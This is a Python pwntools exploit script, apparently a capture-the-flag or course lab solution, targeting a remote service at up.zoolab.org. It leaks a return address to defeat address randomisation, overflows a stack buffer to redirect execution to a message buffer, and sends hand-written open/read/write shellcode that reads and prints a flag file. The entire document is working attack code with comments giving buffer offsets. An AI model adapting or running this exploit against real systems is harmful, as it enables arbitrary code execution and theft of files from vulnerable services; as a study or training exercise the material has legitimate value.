from pwn import *

context.clear(arch = 'amd64')

shellcode_asm = """
    mov rax, 0x0047414c462f
    push rax
    mov rdi, rsp
    xor rsi, rsi
    xor rdx, rdx
    mov rax, 2
    syscall

    mov rdi, rax
    sub rsp, 0x40
    mov rsi, rsp
    mov rdx, 0x40
    xor rax, rax
    syscall

    mov rdi, 1
    mov rsi, rsp
    mov rdx, rax
    mov rax, 1
    syscall

    add rsp, 0x48
    mov rax, 60
    xor rdi, rdi
    syscall
"""
shellcode = asm(shellcode_asm)

HOST = "up.zoolab.org"
PORT = 12342

io = remote(HOST, PORT)

# buf1 在 -0x30，蓋掉 40 + 8(padding?) + sfp(8)
io.recvuntil(b"What's your name? ")
io.send(b'A' * 0x38)
io.recvuntil(b"Welcome, ")

received_data = io.recvuntil(b"\nWhat's the room number? ", drop=True)
leaked_rip_bytes = received_data[0x38 : 0x38 + 8]
if len(leaked_rip_bytes) < 8:
    leaked_rip_bytes = leaked_rip_bytes + (b'\x00' * (8 - len(leaked_rip_bytes)))
leaked_rip = u64(leaked_rip_bytes)
# (call task 的下個 address (return address)) 減掉 (info proc map 找 binary base)
binary_base = leaked_rip - 0x9c99
# (p &msg (msg address)) 減掉 (binary base)
actual_msg_addr = binary_base + 0xef220

io.sendline(b"101")
io.recvuntil(b"What's the customer's name? ")

# buf3 在 -0x90，蓋掉 144 + sfp(8)
overflow_payload = b'B' * 0x98
overflow_payload += p64(actual_msg_addr) # rip
io.send(overflow_payload)

io.recvuntil(b"Leave your message: ")
io.send(shellcode)

io.recvuntil(b"Thank you!\n")
flag = io.recvall(timeout=5)
print("FLAG:", flag.decode(errors='ignore'))

io.close()